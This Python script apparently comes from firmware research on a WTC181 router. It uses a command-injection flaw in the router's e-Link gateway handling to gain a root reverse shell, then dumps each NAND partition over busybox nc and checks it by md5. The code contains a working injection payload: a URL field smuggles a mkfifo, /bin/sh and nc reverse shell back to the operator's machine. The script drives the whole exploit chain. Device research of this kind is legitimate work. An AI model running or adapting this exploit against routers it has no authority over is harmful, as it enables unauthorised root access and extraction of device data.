#!/usr/bin/env python3
"""Dump the WTC181 NAND partitions from the running stock firmware.

Uses the e-Link RCE (exploit/elink_gateway.py) to get a root reverse shell, then pulls
each mtd device over TCP with busybox nc and checks it against md5sum on the router.
Read-only on the router side, except for a lock file and a fifo in /tmp.

Mac must be the router's WAN gateway at 192.168.50.1.
"""
import hashlib
import os
import re
import socket
import subprocess
import sys
import time

HOST = "192.168.50.1"
SHELL_PORT = 4444
DATA_PORT = 5000
HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
OUT = os.path.join(ROOT, "mtd_backup", "full")
WANT = ["factory_boot", "factory_info", "art", "config", "normal_boot", "firmware",
        "rootfs_data", "normal_boot_bak", "firmware_bak", "boot_flag"]
LIVE = {"config", "rootfs_data"}          # mounted UBI, may change between two reads

PAYLOAD = ("http://127.0.0.1/a;[ -f /tmp/rs.lock ] || { touch /tmp/rs.lock; rm -f /tmp/f; "
           "mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | busybox nc %s %d > /tmp/f; "
           "rm -f /tmp/rs.lock; };#" % (HOST, SHELL_PORT))


def listen(port):
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((HOST, port))
    s.listen(1)
    return s


class Shell:
    def __init__(self, conn):
        self.c = conn
        self.n = 0

    def run(self, cmd, timeout=120):
        self.n += 1
        mark = "__END_%d__" % self.n
        self.c.sendall(("%s; echo %s\n" % (cmd, mark)).encode())
        buf = b""
        self.c.settimeout(timeout)
        while mark.encode() not in buf:
            chunk = self.c.recv(65536)
            if not chunk:
                raise RuntimeError("shell closed")
            buf += chunk
        return buf.decode("latin1").split(mark)[0]


def main():
    os.makedirs(OUT, exist_ok=True)
    sh_srv = listen(SHELL_PORT)
    data_srv = listen(DATA_PORT)
    gw = subprocess.Popen([sys.executable, "-u", os.path.join(ROOT, "exploit", "elink_gateway.py"),
                           "-l", "0.0.0.0", "--url", PAYLOAD],
                          stdout=open(os.path.join(OUT, "gateway.log"), "w"), stderr=subprocess.STDOUT)
    try:
        print("[*] waiting for reverse shell (router must dial the fake gateway)...", flush=True)
        sh_srv.settimeout(240)
        conn, addr = sh_srv.accept()
        print("[+] shell from %s:%d" % addr, flush=True)
        sh = Shell(conn)
        time.sleep(1)
        print(sh.run("id; uname -a").strip()[-200:], flush=True)
        mtd = sh.run("cat /proc/mtd")
        open(os.path.join(OUT, "proc_mtd.txt"), "w").write(mtd)
        open(os.path.join(OUT, "cmdline.txt"), "w").write(sh.run("cat /proc/cmdline"))
        parts = {m.group(4): (int(m.group(1)), int(m.group(2), 16))
                 for m in re.finditer(r"mtd(\d+): ([0-9a-f]+) ([0-9a-f]+) \"([^\"]+)\"", mtd)}
        print("[*] partitions:", ", ".join(sorted(parts)), flush=True)
        report = []
        for name in WANT:
            if name not in parts:
                print("[!] missing partition", name, flush=True)
                continue
            num, size = parts[name]
            path = os.path.join(OUT, name + ".bin")
            conn.sendall(("cat /dev/mtd%d | busybox nc %s %d\n" % (num, HOST, DATA_PORT)).encode())
            data_srv.settimeout(60)
            dc, _ = data_srv.accept()
            dc.settimeout(120)
            h = hashlib.md5()
            got = 0
            with open(path, "wb") as f:
                while True:
                    chunk = dc.recv(1 << 16)
                    if not chunk:
                        break
                    f.write(chunk)
                    h.update(chunk)
                    got += len(chunk)
            dc.close()
            remote = re.search(r"([0-9a-f]{32})", sh.run("md5sum /dev/mtd%d" % num, 300))
            remote = remote.group(1) if remote else "?"
            ok = got == size and remote == h.hexdigest()
            note = "OK" if ok else ("LIVE-UBI, differs" if name in LIVE and got == size else "MISMATCH")
            line = "%-16s mtd%-2d size=0x%07x got=0x%07x md5=%s remote=%s %s" % (
                name, num, size, got, h.hexdigest(), remote, note)
            print(line, flush=True)
            report.append(line)
        open(os.path.join(OUT, "report.txt"), "w").write("\n".join(report) + "\n")
        conn.sendall(b"rm -f /tmp/rs.lock; exit\n")
        conn.close()
    finally:
        gw.terminate()


if __name__ == "__main__":
    main()
